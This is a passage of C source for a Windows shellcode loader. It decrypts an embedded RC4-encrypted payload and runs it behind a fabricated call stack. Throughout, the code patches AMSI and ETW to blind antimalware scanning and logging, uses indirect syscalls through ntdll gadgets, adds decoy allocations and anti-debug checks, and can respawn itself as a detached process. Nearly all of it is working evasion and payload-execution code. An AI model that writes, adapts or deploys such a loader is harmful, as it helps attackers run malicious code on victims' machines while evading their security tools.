            NtWriteVm(target, (ptr)saved, written, &rb);
        }
    }

    page  = (ptr)((usize)target & ~(usize)(pageSize - 1));
    delta = (usize)((u8*)target - (u8*)page);
    size  = delta + len;
    if (!NT_SUCCESS(NtProtect(&page, &size, PAGE_EXECUTE_RW, &old))) return 0;
    if (!NT_SUCCESS(NtWriteVm(target, (ptr)patch, len, &written)) || written != len) {
        NtProtect(&page, &size, old, &restore);
        return 0;
    }
    NtProtect(&page, &size, old, &restore);

    {
        PATCH_REC* r = &g_Patches[g_PatchCount++];
        r->addr = target;
        r->len  = len;
        CopyBuf(r->orig, saved, len);
    }
    return 1;
}

/* Returns the number of patches that could not be reverted (0 = clean). */
static int RevertPatches(void) {
    DWORD i;
    int failed = 0;
    for (i = 0; i < g_PatchCount; i++) {
        PATCH_REC* r = &g_Patches[i];
        usize written = 0;
        if (NT_SUCCESS(NtWriteVm(r->addr, (ptr)r->orig, r->len, &written)) && written == r->len)
            continue;
        {
            const usize pageSize = 0x1000;
            ptr  page = (ptr)((usize)r->addr & ~(usize)(pageSize - 1));
            usize delta = (usize)((u8*)r->addr - (u8*)page);
            usize size = delta + r->len;
            ULONG old = 0, restore = 0;
            if (!NT_SUCCESS(NtProtect(&page, &size, PAGE_EXECUTE_RW, &old))) { failed++; continue; }
            written = 0;
            if (!NT_SUCCESS(NtWriteVm(r->addr, (ptr)r->orig, r->len, &written)) || written != r->len)
                failed++;
            NtProtect(&page, &size, old, &restore);
        }
    }
    g_PatchCount = 0;
    return failed;
}

static int PatchAmsi(void) {
#if ENABLE_AMSI_PATCH
    ptr amsi = get_module_by_hash(HashName(NAME_AMSI));
    ptr fn;
    if (!amsi) {
        ptr loadLib = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_LOADLIB)) : 0;
        if (!loadLib) return 0;
        {
            typedef ptr (*fn_lll)(const u16*, ptr, DWORD);
            char namebuf[64];
            u16  path[64];
            int  i;
            DecodeName(NAME_AMSI, namebuf);
            for (i = 0; namebuf[i] && i < 63; i++) path[i] = (u16)namebuf[i];
            path[i] = 0;
            ZeroBuf((volatile u8*)namebuf, sizeof(namebuf));
            amsi = ((fn_lll)loadLib)(path, 0, 0x00000800u);
        }
        if (!amsi) return 0;
    }
    fn = resolve_function(amsi, HashName(NAME_AMSISCAN));
    if (!fn) return 0;
    if (!ApplyPatch(fn, kPatchRet0, sizeof(kPatchRet0))) return 0;
    fn = resolve_function(amsi, HashName(NAME_AMSISESSION));
    if (fn) ApplyPatch(fn, kPatchRet0, sizeof(kPatchRet0));
    TRACE("amsi neutralised");
    return 1;
#else
    return 0;
#endif
}

static int PatchEtw(void) {
#if ENABLE_ETW_PATCH
    static const int ids[3] = { NAME_ETWWRITE, NAME_ETWFULL, NAME_ETWXFER };
    int i, n = 0;
    for (i = 0; i < 3; i++) {
        ptr fn = resolve_function(g_hNtdll, HashName(ids[i]));
        if (!fn) continue;
        if (ApplyPatch(fn, kPatchRet0, sizeof(kPatchRet0))) n++;
    }
    TRACE("etw neutralised (%d)", n);
    return n;
#else
    return 0;
#endif
}

/* ================================================================== */
/* 14. The fabricated stack                                             */
/* ================================================================== */

typedef struct {
    ptr   region;
    usize size;
    ptr   rsp;
    u64   stackBase;
    u64   stackLimit;
    int   inImage;
} FAKE_STACK;

static ptr PickExport(ptr module, u32 index) {
    MY_DOS_HEADER* dos;
    MY_NT_HEADERS* nt;
    DWORD expRva, img_size;
    MY_EXPORT_DIRECTORY* ed;
    DWORD* fa;
    DWORD i, count;
    if (!module) return 0;
    dos = (MY_DOS_HEADER*)module;
    if (dos->e_magic != MY_DOS_SIGNATURE) return 0;
    if (dos->e_lfanew < (i32)sizeof(MY_DOS_HEADER) || dos->e_lfanew > 0x10000) return 0;
    nt = (MY_NT_HEADERS*)((u8*)module + dos->e_lfanew);
    if (nt->Signature != MY_NT_SIGNATURE) return 0;
    img_size = nt->OptionalHeader.SizeOfImage;
    if (!img_size) return 0;
    expRva = nt->OptionalHeader.DataDirectory[MY_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!expRva || expRva >= img_size) return 0;
    if (img_size < (DWORD)sizeof(MY_EXPORT_DIRECTORY)) return 0;
    if (expRva > img_size - (DWORD)sizeof(MY_EXPORT_DIRECTORY)) return 0;
    ed = (MY_EXPORT_DIRECTORY*)((u8*)module + expRva);
    if (!ed->NumberOfFunctions) return 0;
    if (ed->AddressOfFunctions == 0 || ed->AddressOfFunctions >= img_size) return 0;
    /* clamp count to what actually fits in the image */
    count = ed->NumberOfFunctions;
    if ((usize)count > (img_size - ed->AddressOfFunctions) / sizeof(DWORD))
        count = (DWORD)((img_size - ed->AddressOfFunctions) / sizeof(DWORD));
    fa = (DWORD*)((u8*)module + ed->AddressOfFunctions);
    for (i = 0; i < count; i++) {
        u32 rva = fa[i];
        if (!rva || rva >= img_size) continue;
        if (index == 0) return (ptr)((u8*)module + rva);
        index--;
    }
    return 0;
}

static ptr PickPlausibleCodeAddr(void) {
    ptr bases[2];
    int n = 0, i;
    bases[n++] = g_hKernel32;
    bases[n++] = g_hNtdll;
    for (i = 0; i < n; i++) {
        if (!bases[i]) continue;
        {
            ptr e = PickExport(bases[i], RngRange(512));
            if (e) return e;
        }
    }
    return g_hNtdll ? g_hNtdll : (g_hKernel32 ? g_hKernel32 : 0);
}

static ptr FindCallReturn(ptr func, DWORD maxBytes) {
    u8* p = (u8*)follow_stub(func);
    u8* limit = p + maxBytes;
    ptr last = 0;
    while (p < limit) {
        int len = decode_insn_len(p, (usize)(limit - p));
        if (len <= 0) { p++; continue; }
        if (p[0] == 0xE8) last = (ptr)(p + 5);
        else if (p[0] == 0xFF && len >= 2) {
            int reg = (p[1] >> 3) & 7;
            if (reg == 2 || reg == 3 || reg == 4 || reg == 5) last = (ptr)(p + len);
        }
        if (p[0] == 0xC3 || p[0] == 0xC2) {
            if (last) return last;
            return (ptr)(p + len);
        }
        p += len;
    }
    return last;
}

static int BuildFakeStack(FAKE_STACK* fs) {
    ptr region = 0;
    usize size;
    u8 *chainTop, *frameBase;
    ptr rtlUserThreadStart = 0, baseThreadInitThunk = 0;
    ptr raKernel32 = 0, raNtdll = 0;
    ptr teb = GetTEB();
    u64 realBase = 0, realLimit = 0;
    int i;

    ZeroBuf((volatile u8*)fs, sizeof(*fs));

    if (teb) {
        realBase  = *(u64*)((u8*)teb + TEB_STACK_BASE);
        realLimit = *(u64*)((u8*)teb + TEB_STACK_LIMIT);
    }
    size = (realBase > realLimit) ? (usize)(realBase - realLimit) : FAKE_STACK_FALLBACK;
    if (size < 0x10000) size = FAKE_STACK_FALLBACK;
    size = (size + 0xFFF) & ~(usize)0xFFF;

    if (!NT_SUCCESS(NtAllocate(&region, &size, PAGE_READWRITE, MEM_COMMIT | MEM_RESERVE)))
        return 0;

    if (g_hNtdll)    rtlUserThreadStart  = resolve_function(g_hNtdll, HashName(NAME_RTLUSTART));
    if (g_hKernel32) baseThreadInitThunk = resolve_function(g_hKernel32, HashName(NAME_BASETHREAD));
    if (baseThreadInitThunk) raKernel32 = FindCallReturn(baseThreadInitThunk, 0x80);
    if (rtlUserThreadStart)  raNtdll    = FindCallReturn(rtlUserThreadStart, 0x100);

    chainTop = (u8*)region + size;
    chainTop = (u8*)(((usize)chainTop) & ~(usize)0xF);
    frameBase = chainTop - (usize)FAKE_STACK_FRAMES * FRAME_STRIDE;
    if ((usize)frameBase < (usize)region + 0x1000) { NtFree(region); return 0; }

    for (i = 0; i < FAKE_STACK_FRAMES; i++) {
        u8* f = frameBase + (usize)i * FRAME_STRIDE;
        u64* q = (u64*)f;
        ptr ra;
        int j;
        if (i == 1 && raKernel32) ra = raKernel32;
        else if (i == 2 && raNtdll) ra = raNtdll;
        else {
            ptr fn  = PickPlausibleCodeAddr();
            ptr mid = fn ? FindCallReturn(fn, 0xC0) : 0;
            ra = mid ? mid : fn;
        }
        q[0] = (u64)ra;
        q[1] = (i + 1 < FAKE_STACK_FRAMES)
             ? (u64)(frameBase + (usize)(i + 1) * FRAME_STRIDE)
             : (u64)frameBase;
        for (j = 2; j < FRAME_STRIDE / 8; j++) {
            u64 v;
            switch (j & 3) {
            case 0:  v = (u64)PickPlausibleCodeAddr(); break;
            case 1:  v = GetTickCountQuad(); break;
            case 2:  v = (u64)(region + size); break;
            default: v = RngNext(); break;
            }
            q[j] = v;
        }
    }

    fs->region     = region;
    fs->size       = size;
    fs->inImage    = 0;
    /* frameBase is 16-byte aligned (chainTop aligned, stride a multiple of 16).
     * rsp = frameBase makes the CALL site 16n-aligned as the ABI requires.
     * The payload entry RSP = frameBase-8 (16n-8), standard for a called function. */
    fs->rsp        = (ptr)frameBase;
    fs->stackLimit = (u64)region;
    fs->stackBase  = (u64)(region + size);
    return 1;
}

static void ApplyTebStack(FAKE_STACK* fs, u64* savedBase, u64* savedLimit) {
    ptr teb = GetTEB();
    if (!teb) return;
    *savedBase  = *(u64*)((u8*)teb + TEB_STACK_BASE);
    *savedLimit = *(u64*)((u8*)teb + TEB_STACK_LIMIT);
    *(u64*)((u8*)teb + TEB_STACK_BASE)  = fs->stackBase;
    *(u64*)((u8*)teb + TEB_STACK_LIMIT) = fs->stackLimit;
}

static void RestoreTebStack(u64 savedBase, u64 savedLimit) {
    ptr teb = GetTEB();
    if (!teb) return;
    *(u64*)((u8*)teb + TEB_STACK_BASE)  = savedBase;
    *(u64*)((u8*)teb + TEB_STACK_LIMIT) = savedLimit;
}

/* ================================================================== */
/* 15. Decoys                                                          */
/* ================================================================== */

typedef struct {
    ptr   base;
    usize size;
    ULONG protect;
    int   used;
} DECOY;

static void CreateDecoys(DECOY* decoys, usize realSize, const u8* blob, usize blobLen) {
    int i;
    static const ULONG protos[4] = { PAGE_READWRITE, PAGE_READWRITE, PAGE_READWRITE, PAGE_EXECUTE_READ };
    static const ULONG types[4]  = { MEM_COMMIT | MEM_RESERVE, MEM_COMMIT | MEM_RESERVE,
                                     MEM_COMMIT | MEM_PRIVATE, MEM_COMMIT | MEM_RESERVE };

    for (i = 0; i < DECOY_COUNT; i++) {
        usize size = realSize + 0x100 + (usize)RngRange(0x6000);
        ptr  alloc = 0;
        ULONG type = types[RngRange(4)];
        decoys[i].base = 0;
        decoys[i].size = 0;
        decoys[i].protect = protos[RngRange(4)];
        decoys[i].used = 0;

        if (!NT_SUCCESS(NtAllocate(&alloc, &size, PAGE_READWRITE, type))) continue;

        if (blob && blobLen) {
            usize off = 0;
            while (off + blobLen <= size) {
                CopyBuf((u8*)alloc + off, blob, blobLen);
                off += blobLen;
            }
            if (off < size) {
                usize rest = size - off;
                usize k = 0;
                while (k < rest) {
                    u64 v = 0x0011223344556677ull;
                    CopyBuf((u8*)alloc + off + k, (const u8*)&v, (rest - k) > 8 ? 8 : (rest - k));
                    k += 8;
                }
            }
        } else {
            RngFill((u8*)alloc, size);
        }

        decoys[i].base = alloc;
        decoys[i].size = size;
        decoys[i].used = 1;
        if ((i & 1) == 0) DelayMs(1 + RngRange(2));
    }
}

static void FreeDecoys(DECOY* decoys) {
    int i;
    for (i = 0; i < DECOY_COUNT; i++) {
        int idx = (int)RngRange(DECOY_COUNT);
        if (decoys[idx].used) {
            ZeroBuf((volatile u8*)decoys[idx].base, decoys[idx].size);
            NtFree(decoys[idx].base);
            decoys[idx].used = 0;
            decoys[idx].base = 0;
        }
    }
    for (i = 0; i < DECOY_COUNT; i++) {
        if (decoys[i].used) {
            ZeroBuf((volatile u8*)decoys[i].base, decoys[i].size);
            NtFree(decoys[i].base);
            decoys[i].used = 0;
        }
    }
}

/* ================================================================== */
/* 16. The payload area - image backed, never a private allocation      */
/* ================================================================== */

static u8 g_PayloadArea[PAYLOAD_AREA_SIZE] __attribute__((aligned(0x1000)));

/* ================================================================== */
/* 17. Payload handling                                                 */
/* ================================================================== */

static int DecryptPayload(const u8* blobIn, usize blobLen, u8* out, usize outCap, usize* outLen) {
    RC4_CTX ctx;
    u8 mainKey[KEY_LENGTH] = MAIN_KEY;
    usize off = 0;
    int insns = 0;

    *outLen = 0;
    if (!blobLen || !out || outCap < blobLen) return 0;
    CopyBuf(out, blobIn, blobLen);
    RC4_Init(&ctx, mainKey, KEY_LENGTH);
    RC4_Crypt(&ctx, out, (DWORD)blobLen);
    ZeroBuf((volatile u8*)&ctx, sizeof(ctx));
    ZeroBuf((volatile u8*)mainKey, KEY_LENGTH);

    while (off < blobLen && insns < PAYLOAD_MIN_INSNS) {
        int len = decode_insn_len(out + off, blobLen - off);
        if (len <= 0) break;
        off += (usize)len;
        insns++;
    }
    if (insns < PAYLOAD_MIN_INSNS) { ZeroBuf((volatile u8*)out, blobLen); return 0; }

    *outLen = blobLen;
    return 1;
}

/* ================================================================== */
/* 18. Console handling and detachment                                 */
/* ================================================================== */

#define LOAD_LIBRARY_SEARCH_SYSTEM32 0x00000800u

static void IgnoreCtrlC(void) {
    ptr fn = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_SETCC)) : 0;
    if (fn) {
        typedef BOOL (*fn_sccc)(ptr, DWORD);
        ((fn_sccc)fn)(0, 1);
    }
}

static int CommandLineHas(const char* flag) {
    char *cmdline = 0;
    ptr fn = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_GETCMDLINE)) : 0;
    if (!fn) return 0;
    { typedef char *(*fn_gcl)(void); cmdline = ((fn_gcl)fn)(); }
    return cmdline_has_flag(cmdline, flag);
}

static int SpawnDetachedChild(void) {
    ptr fnCP, fnPath, fnClose;
    u16 path[MAX_PATH_W];
    u16 cmd[MAX_PATH_W + 64];
    DWORD n = 0, i;
    int ok;
    MY_STARTUPINFOW si;
    MY_PROCESS_INFORMATION pi;

    fnPath = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_GETMODPATH)) : 0;
    fnCP   = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_CREATEPROC)) : 0;
    if (!fnPath || !fnCP) return 0;

    ZeroBuf((volatile u8*)path, sizeof(path));
    ZeroBuf((volatile u8*)cmd, sizeof(cmd));
    {
        typedef DWORD (*fn_gmfn)(ptr, ptr, DWORD);
        ((fn_gmfn)fnPath)(0, path, MAX_PATH_W);
    }
    cmd[n++] = (u16)'"';
    for (i = 0; path[i] && n + 2 < MAX_PATH_W + 64; i++) cmd[n++] = path[i];
    cmd[n++] = (u16)'"';
    cmd[n++] = (u16)' ';
    cmd[n++] = (u16)'-'; cmd[n++] = (u16)'-';
    cmd[n++] = (u16)'p'; cmd[n++] = (u16)'a'; cmd[n++] = (u16)'y';
    cmd[n++] = (u16)'l'; cmd[n++] = (u16)'o'; cmd[n++] = (u16)'a';
    cmd[n++] = (u16)'d';
    cmd[n] = 0;

    ZeroBuf((volatile u8*)&si, sizeof(si));
    ZeroBuf((volatile u8*)&pi, sizeof(pi));
    si.cb = (DWORD)sizeof(si);
    {
        typedef BOOL (*fn_cp)(ptr, ptr, ptr, ptr, BOOL, DWORD, ptr, ptr, ptr, ptr);
        ok = ((fn_cp)fnCP)(0, cmd, 0, 0, MY_FALSE, DETACHED_PROCESS_FLAG, 0, 0, &si, &pi);
    }
    if (!ok) return 0;

    {
        ptr fnWait = resolve_function(g_hKernel32, HashName(NAME_WAITSINGLE));
        if (fnWait) {
            typedef DWORD (*fn_wfso)(ptr, DWORD);
            DWORD ws = ((fn_wfso)fnWait)(pi.hProcess, 500);
            /* WAIT_OBJECT_0 (0x0)   = child exited within 500 ms — it ran, treat as success.
             * WAIT_TIMEOUT  (0x102) = child still alive — detach confirmed, success.
             * WAIT_FAILED   (0xFFFF…) = the wait call itself failed — treat as spawn failure. */
            if (ws == 0xFFFFFFFFu) ok = 0;
        }
    }
    fnClose = resolve_function(g_hKernel32, HashName(NAME_CLOSEHANDLE));
    if (fnClose) {
        typedef BOOL (*fn_ch)(ptr);
        if (pi.hThread)  ((fn_ch)fnClose)(pi.hThread);
        if (pi.hProcess) ((fn_ch)fnClose)(pi.hProcess);
    }
    return ok;
}

/* ================================================================== */
/* 19. Execution                                                        */
/* ================================================================== */

static int InitSyscalls(void) {
    ptr a, b, c, d, e, f, h, k;

    g_hNtdll = get_module_by_hash(HashName(NAME_NTDLL));
    if (!g_hNtdll) return 0;
    g_hKernel32 = get_module_by_hash(HashName(NAME_KERNEL32));

    a = resolve_function(g_hNtdll, HashName(NAME_NT_ALLOC));
    b = resolve_function(g_hNtdll, HashName(NAME_NT_PROTECT));
    c = resolve_function(g_hNtdll, HashName(NAME_NT_FREE));
    d = resolve_function(g_hNtdll, HashName(NAME_NT_DELAY));
    e = resolve_function(g_hNtdll, HashName(NAME_NT_QPROC));
    f = resolve_function(g_hNtdll, HashName(NAME_NT_SETTHR));
    h = resolve_function(g_hNtdll, HashName(NAME_NT_GETCTX));
    k = resolve_function(g_hNtdll, HashName(NAME_NT_WRITEVM));
    if (!a || !b || !c || !d) return 0;

    if (!resolve_stub_ex(a, &g_SsnAllocate,    &g_GadgetAllocate))    return 0;
    if (!resolve_stub_ex(b, &g_SsnProtect,     &g_GadgetProtect))     return 0;
    if (!resolve_stub_ex(c, &g_SsnFree,        &g_GadgetFree))        return 0;
    if (!resolve_stub_ex(d, &g_SsnDelay,       &g_GadgetDelay))       return 0;
    if (e) resolve_stub_ex(e, &g_SsnQueryProcess,  &g_GadgetQueryProcess);
    if (f) resolve_stub_ex(f, &g_SsnSetThreadInfo, &g_GadgetSetThreadInfo);
    if (h) resolve_stub_ex(h, &g_SsnGetContext,    &g_GadgetGetContext);
    if (k) resolve_stub_ex(k, &g_SsnWriteVm,       &g_GadgetWriteVm);

    g_PoolCount = CollectStubGadgets(g_hNtdll, g_Pool, GADGET_POOL);
    if (!g_PoolCount) {
        g_Pool[0] = g_GadgetAllocate; g_PoolCount = 1;
    }
    g_RetPoolCount = CollectRetGadgets(g_hNtdll, g_RetPool, RET_GADGETS, 1);
    if (!g_RetPoolCount)
        g_RetPoolCount = CollectRetGadgets(g_hNtdll, g_RetPool, RET_GADGETS, 0);
    if (!g_RetPoolCount) return 0;
    g_RetGadget = g_RetPool[0];

    TRACE("syscalls ready: %u ntdll gadgets, %u ret gadgets", g_PoolCount, g_RetPoolCount);
    return 1;
}

/*
 * Returns:
 *   1  — EnableUserShadowStack confirmed SET; use CET-safe path.
 *   0  — EnableUserShadowStack confirmed CLEAR; spoof is safe.
 *  -1  — Policy state unknown (API absent or query failed); err on the
 *         side of safety and use the CET-safe path anyway.
 */
static int ShadowStackLikely(void) {
    ptr fn = g_hKernel32 ? resolve_function(g_hKernel32, HashName(NAME_MITPOLICY)) : 0;
    u32 policy = 0;
    BOOL ok;
    if (!fn) return -1;  /* API absent: state unknown */
    /*
     * GetProcessMitigationPolicy(HANDLE, PROCESS_MITIGATION_POLICY, PVOID, SIZE_T)
     * Fourth argument is SIZE_T, not DWORD — use usize.
     *
     * ProcessUserShadowStackPolicy = 15.  Available on Windows 10 2004+ (Build 19041).
     * The output struct is a DWORD of flags: bit 0 = EnableUserShadowStack.
     */
    {
        typedef BOOL (*fn_gpmp)(ptr, DWORD, ptr, usize);
        ok = ((fn_gpmp)fn)((ptr)(usize)-1,
                           PROCESS_MITIGATION_USS_POLICY_ID,
                           &policy, (usize)sizeof(policy));
    }
    if (!ok) return -1;  /* query failed: state unknown */
    return (policy & 1u) ? 1 : 0;
}

int ExecuteShellcode(u8* encShellcode, usize encLen) {
    DECOY decoys[DECOY_COUNT];
    FAKE_STACK fs;
    u8* payload = 0;
    usize payloadLen = 0;
    u64 savedBase = 0, savedLimit = 0;
    int result = 0;
    int tebPatched = 0;

    ZeroBuf((volatile u8*)decoys, sizeof(decoys));
    ZeroBuf((volatile u8*)&fs, sizeof(fs));

    /* — Initialisation — */
    TRACE("initialising");
    if (!InitSyscalls()) { TRACE("init failed"); return LOADER_EINIT; }

    {
        int cet = ShadowStackLikely();
        if (cet != 0) {
            g_NoSpoof = 1;
            if (cet > 0)
                TRACE("shadow stack detected, using CET-safe entry");
            else
                TRACE("shadow stack state unknown, using CET-safe entry");
        }
    }

    {
        u64 seed = GetTickCountQuad() ^ ReadTsc() ^ (u64)(usize)encShellcode;
        seed ^= seed >> 33;
        seed *= 0xFF51AFD7ED558CCDull;
        seed ^= seed >> 33;
        RngSeed(seed);
    }

    if (!g_NoPatch) {
#if ENABLE_ETW_PATCH
        PatchEtw();
#endif
#if ENABLE_AMSI_PATCH
        PatchAmsi();
#endif
    }

    /* — Validation — */
    if (!g_Quiet) {
        TRACE("anti-debug checks");
        if (!IsSafeToExecute()) { TRACE("not safe"); result = LOADER_EUNSAFE; goto cleanup; }
    }

#if ALLOW_DECOYS
    CreateDecoys(decoys, encLen, encShellcode, encLen);
#endif

    /* — Configuration / decryption — */
    if (!DecryptPayload(encShellcode, encLen, g_PayloadArea, sizeof(g_PayloadArea), &payloadLen)) {
        TRACE("decryption failed");
        result = LOADER_EPAYLOAD;
        goto cleanup;
    }
    payload = g_PayloadArea;
    TRACE("payload staged (%llu bytes)", (unsigned long long)payloadLen);

    ZeroBuf((volatile u8*)encShellcode, encLen);

    if (!BuildFakeStack(&fs)) { TRACE("fake stack failed"); result = LOADER_ESTACK; goto cleanup; }
    TRACE("fake stack at %p (%llu bytes)", fs.rsp, (unsigned long long)fs.size);

    {
        ptr  b = g_PayloadArea;
        usize s = sizeof(g_PayloadArea);
        ULONG old = 0;
        if (!NT_SUCCESS(NtProtect(&b, &s, PAGE_EXECUTE_READ, &old))) {
            TRACE("NtProtect on the payload failed");
            result = LOADER_EPROT;
            goto cleanup;
        }
    }

    ApplyTebStack(&fs, &savedBase, &savedLimit);
    tebPatched = 1;

    /* — Execution — */
    TRACE("running the payload");
    g_ScReturn = 0;
    CallShellcodeFakeStack(payload, fs.rsp);
    TRACE("payload returned");

cleanup:
    /* — Cleanup — */
    if (tebPatched) RestoreTebStack(savedBase, savedLimit);

    {
        int clean = RevertPatches();
        if (clean) {
            TRACE("patch revert: %d record(s) failed to restore", clean);
            result = LOADER_ECLEAN;
        }
    }

    g_RealRsp = 0;
    g_RetGadget = 0;

    if (fs.region) {
        ZeroBuf((volatile u8*)fs.region, fs.size);
        if (!fs.inImage) NtFree(fs.region);
    }
#if ALLOW_DECOYS
    FreeDecoys(decoys);
#else
    (void)decoys;
#endif
    if (payload) {
        ptr  b = g_PayloadArea;
        usize sz = sizeof(g_PayloadArea);
        ULONG old = 0;
        NtProtect(&b, &sz, PAGE_READWRITE, &old);
        ZeroBuf((volatile u8*)payload, payloadLen);
    }
    return result;
}

/* ================================================================== */
/* 20. Entry point                                                      */
/* ================================================================== */

void LoaderMain(void) {
    int result = LOADER_OK;
    g_hNtdll    = get_module_by_hash(HashName(NAME_NTDLL));
    g_hKernel32 = get_module_by_hash(HashName(NAME_KERNEL32));

    IgnoreCtrlC();

    if (CommandLineHas("--no-spoof")) g_NoSpoof = 1;
    if (CommandLineHas("--no-patch")) g_NoPatch = 1;
    if (CommandLineHas("--quiet")) { g_NoPatch = 1; g_Quiet = 1; }

    if (CommandLineHas("--detach") && !CommandLineHas("--payload")) {
        if (SpawnDetachedChild()) {
            TRACE("detached child spawned");
            goto done;
        }
        TRACE("spawn failed, running here");
    }

    result = ExecuteShellcode(encrypted_shellcode, encrypted_shellcode_len);

done:
    TRACE("exit code %d", result);
#ifdef LOADER_NO_CRT
    {
        ptr fn = g_hNtdll ? resolve_function(g_hNtdll, HashName(NAME_NT_TERM)) : 0;
        if (fn) {
            DWORD ssn = 0; ptr gadget = 0;
            if (resolve_stub_ex(fn, &ssn, &gadget)) {
                /* g_RetGadget was zeroed in ExecuteShellcode cleanup; force the
                 * plain-call path so DoSyscall6 does not use it as a spoof address. */
                g_NoSpoof = 1;
                DoSyscall6(ssn, gadget, (ULONG64)(usize)-1, (ULONG64)(u32)result, 0, 0, 0, 0);
            }
        }
    }
    __builtin_trap();
#else
    (void)result;
#endif
}

#ifdef LOADER_NO_CRT
__asm__(
    ".text\n"
    ".globl mainCRTStartup\n"
    ".intel_syntax noprefix\n"
    "mainCRTStartup:\n"
    "    and  rsp, -16\n"
    "    sub  rsp, 0x20\n"
    "    call LoaderMain\n"
    "    ud2\n"
    ".att_syntax\n"
);
#else
int main(void) {
    LoaderMain();
    return 0;
}
#endif

/* encrypted_shellcode[] and encrypted_shellcode_len are defined in payload.c.
 * Use tools/encrypt_shellcode.py to generate a new payload.c from a .bin. */
